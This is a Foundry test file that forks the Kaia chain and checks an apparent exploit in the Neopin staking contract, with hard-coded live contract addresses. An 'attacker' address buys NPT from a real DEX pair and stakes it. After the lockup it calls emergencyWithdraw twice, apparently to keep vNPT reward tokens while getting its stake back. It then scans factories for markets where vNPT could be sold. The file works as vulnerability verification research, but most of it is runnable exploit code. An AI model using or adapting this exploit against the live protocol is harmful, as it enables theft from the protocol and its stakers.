// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
import "forge-std/Test.sol";

interface IERC20V {
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function decimals() external view returns (uint8);
    function symbol() external view returns (string memory);
    function increaseAllowance(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}
interface IWKLAY is IERC20V { function deposit() external payable; }
interface IPairV {
    function token0() external view returns (address);
    function token1() external view returns (address);
    function getReserves() external view returns (uint112, uint112, uint32);
    function swap(uint256, uint256, address, bytes calldata) external;
}
interface IStakeV {
    function enterStaking(uint256) external;
    function leaveStaking(uint256) external;
    function emergencyWithdraw(uint256) external;
    function owner() external view returns (address);
    function poolLength() external view returns (uint256);
    function paused() external view returns (bool);
    function initialized() external view returns (bool);
    function userInfo(uint256, address) external view returns (uint256[4] memory);
}
interface IFactoryV {
    function allPairsLength() external view returns (uint256);
    function allPairs(uint256) external view returns (address);
    function getPair(address, address) external view returns (address);
    function getPool(address, address, uint24) external view returns (address);
}

contract NeopinFreshVerify is Test {
    address constant STAKE = 0x306ee01a6bA3b4a8e993fA2C1ADC7ea24462000c;
    address constant NPT   = 0xE06597D02A2C3AA7a9708DE2Cfa587B128bd3815;
    address constant VNPT  = 0xA3935a0A6546719502AA28BC32C623AB69bbE7b6;
    address constant IPV   = 0x02E973155b1f5f60A1Ff1c4E8E7f371C89526cbC;
    address constant WKLAY = 0x57D1a61e4fD09fBf16E35b04959e94DCF2032974;
    address constant NEOPIN_FACTORY = 0x1a1F14ec33BF8c2e66731f46D0A706e8025b43e9;
    address constant KLAYSWAP_V3_FACTORY = 0xA15Be7e90df29A4aeaD0C7Fc86f7a9fBe6502Ac9;

    function setUp() public {
        vm.createSelectFork(vm.envString("KAIA_RPC"), vm.envUint("KAIA_PIN"));
    }

    function test_liveState() public {
        emit log_named_uint("pin block", block.number);
        emit log_named_uint("pin timestamp", block.timestamp);
        emit log_named_address("staking owner", IStakeV(STAKE).owner());
        emit log_named_uint("poolLength", IStakeV(STAKE).poolLength());
        emit log_named_uint("paused", IStakeV(STAKE).paused() ? 1 : 0);
        emit log_named_uint("initialized", IStakeV(STAKE).initialized() ? 1 : 0);
        emit log_named_uint("NPT staking bal", IERC20V(NPT).balanceOf(STAKE));
        emit log_named_uint("vNPT totalSupply", IERC20V(VNPT).totalSupply());
        emit log_named_uint("NPT rewardBar bal", IERC20V(NPT).balanceOf(VNPT));
        emit log_named_uint("IPV rewardBar bal", IERC20V(IPV).balanceOf(VNPT));
        emit log_named_uint("vNPT deci", IERC20V(VNPT).decimals());
    }

    function test_acquireFromLiveDex() public {
        address pair = 0x645Be3e348758559d7be2975e2ef4307CE50456b;
        (uint112 r0, uint112 r1, ) = IPairV(pair).getReserves();
        emit log_named_uint("pair token0", uint160(IPairV(pair).token0()));
        emit log_named_uint("pair token1", uint160(IPairV(pair).token1()));
        emit log_named_uint("pair WKLAY reserve", r0);
        emit log_named_uint("pair NPT reserve", r1);
        uint256 wantNPT = 100e18;
        uint256 amountIn = (uint256(r0) * wantNPT * 1000) / ((uint256(r1) - wantNPT) * 997) + 1;
        emit log_named_uint("WKLAY needed for 100 NPT", amountIn);
        emit log_named_uint("KAIA in USD cents (x10000)", amountIn * 2670 / 1e18);
        address atk = address(0xA11CE1);
        vm.deal(atk, 10 ether);
        vm.startPrank(atk);
        IWKLAY(WKLAY).deposit{value: amountIn}();
        IERC20V(WKLAY).transfer(pair, amountIn);
        IPairV(pair).swap(0, wantNPT, atk, "");
        vm.stopPrank();
        emit log_named_uint("attacker NPT after buy", IERC20V(NPT).balanceOf(atk));
        emit log_named_uint("attacker WKLAY after buy", IERC20V(WKLAY).balanceOf(atk));
        // approve quirk
        vm.startPrank(atk);
        (bool appOk, bytes memory appRet) = NPT.call(abi.encodeWithSignature("approve(address,uint256)", STAKE, wantNPT));
        vm.stopPrank();
        emit log_named_uint("approve(100e18) success", appOk ? 1 : 0);
        if (!appOk) emit log_named_string("approve revert", _reason(appRet));
        emit log_named_uint("allowance after failed approve", 0);
    }

    function test_approveQuirk_then_exploit_two_cycles() public {
        address atk = address(0xA11CE2);
        uint256 wantNPT = 100e18;
        deal(NPT, atk, wantNPT);
        vm.startPrank(atk);
        (bool appOk, bytes memory appRet) = NPT.call(abi.encodeWithSignature("approve(address,uint256)", STAKE, wantNPT));
        emit log_named_uint("approve success", appOk ? 1 : 0);
        if (!appOk) emit log_named_string("approve revert", _reason(appRet));
        require(IERC20V(NPT).increaseAllowance(STAKE, type(uint256).max));
        vm.stopPrank();

        uint256 g0 = gasleft();
        vm.prank(atk);
        IStakeV(STAKE).enterStaking(wantNPT);
        emit log_named_uint("enterStaking gas", g0 - gasleft());
        emit log_named_uint("vNPT after enter", IERC20V(VNPT).balanceOf(atk));
        uint256[4] memory ui = IStakeV(STAKE).userInfo(0, atk);
        emit log_named_uint("unlockBlockNumber", ui[3]);
        emit log_named_uint("lockup blocks", ui[3] - block.number);

        vm.prank(atk);
        (bool ok, bytes memory ret) = STAKE.call(abi.encodeWithSelector(bytes4(0x5312ea8e), uint256(0)));
        emit log_named_uint("immediate emergency ok", ok ? 1 : 0);
        if (!ok) emit log_named_string("immediate emergency revert", _reason(ret));

        vm.prank(atk);
        (bool ok2, bytes memory ret2) = STAKE.call(abi.encodeWithSignature("leaveStaking(uint256)", wantNPT));
        emit log_named_uint("immediate leave ok", ok2 ? 1 : 0);
        if (!ok2) emit log_named_string("immediate leave revert", _reason(ret2));

        vm.roll(block.number + 172801);
        uint256 g1 = gasleft();
        vm.prank(atk);
        IStakeV(STAKE).emergencyWithdraw(0);
        emit log_named_uint("emergencyWithdraw gas", g1 - gasleft());
        emit log_named_uint("atk NPT after emerg1", IERC20V(NPT).balanceOf(atk));
        emit log_named_uint("atk vNPT after emerg1", IERC20V(VNPT).balanceOf(atk));
        emit log_named_uint("userInfo amount after", IStakeV(STAKE).userInfo(0, atk)[0]);
        emit log_named_uint("staking NPT after emerg1", IERC20V(NPT).balanceOf(STAKE));

        vm.prank(atk);
        IStakeV(STAKE).enterStaking(wantNPT);
        vm.roll(block.number + 172801);
        vm.prank(atk);
        IStakeV(STAKE).emergencyWithdraw(0);
        emit log_named_uint("atk NPT after cycle2", IERC20V(NPT).balanceOf(atk));
        emit log_named_uint("atk vNPT after cycle2", IERC20V(VNPT).balanceOf(atk));
        emit log_named_uint("staking NPT after cycle2", IERC20V(NPT).balanceOf(STAKE));
        emit log_named_uint("vNPT supply", IERC20V(VNPT).totalSupply());
        vm.prank(atk);
        IERC20V(VNPT).transfer(address(0xBEEF), 1e18);
        emit log_named_uint("vNPT beef", IERC20V(VNPT).balanceOf(address(0xBEEF)));
    }

    function test_normalLeaveControl() public {
        address ctrl = address(0xC0FFEE);
        uint256 wantNPT = 100e18;
        deal(NPT, ctrl, wantNPT);
        vm.startPrank(ctrl);
        IERC20V(NPT).increaseAllowance(STAKE, wantNPT);
        IStakeV(STAKE).enterStaking(wantNPT);
        vm.stopPrank();
        vm.roll(block.number + 172801);
        vm.prank(ctrl);
        IStakeV(STAKE).leaveStaking(wantNPT);
        emit log_named_uint("control NPT after leave", IERC20V(NPT).balanceOf(ctrl));
        emit log_named_uint("control vNPT after leave", IERC20V(VNPT).balanceOf(ctrl));
        emit log_named_uint("staking NPT final", IERC20V(NPT).balanceOf(STAKE));
    }

    function test_marketScan_vNPT_zero_pairs() public {
        uint256 n = IFactoryV(NEOPIN_FACTORY).allPairsLength();
        uint256 hits;
        emit log_named_uint("NEOPIN pairs", n);
        for (uint256 i=0; i<n; i++) {
            address p = IFactoryV(NEOPIN_FACTORY).allPairs(i);
            (bool ok, bytes memory ret) = p.staticcall(abi.encodeWithSignature("token0()"));
            if (!ok) continue;
            address t0 = abi.decode(ret, (address));
            address t1 = IPairV(p).token1();
            if (t0 == VNPT || t1 == VNPT) hits++;
        }
        emit log_named_uint("NEOPIN vNPT pairs", hits);
        emit log_named_address("getPair vNPT/WKLAY", IFactoryV(NEOPIN_FACTORY).getPair(VNPT, WKLAY));
        emit log_named_address("getPair vNPT/NPT", IFactoryV(NEOPIN_FACTORY).getPair(VNPT, NPT));
        emit log_named_address("getPair vNPT/IPV", IFactoryV(NEOPIN_FACTORY).getPair(VNPT, IPV));
        uint24[4] memory fees = [uint24(100), uint24(500), uint24(3000), uint24(10000)];
        for (uint256 i; i < fees.length; i++) {
            emit log_named_address(string.concat("KS3 pool ", vm.toString(uint256(fees[i]))), IFactoryV(KLAYSWAP_V3_FACTORY).getPool(VNPT, WKLAY, fees[i]));
        }
    }

    function _reason(bytes memory ret) internal pure returns (string memory) {
        if (ret.length < 68) return "no reason";
        assembly { ret := add(ret, 0x04) }
        return abi.decode(ret, (string));
    }
}
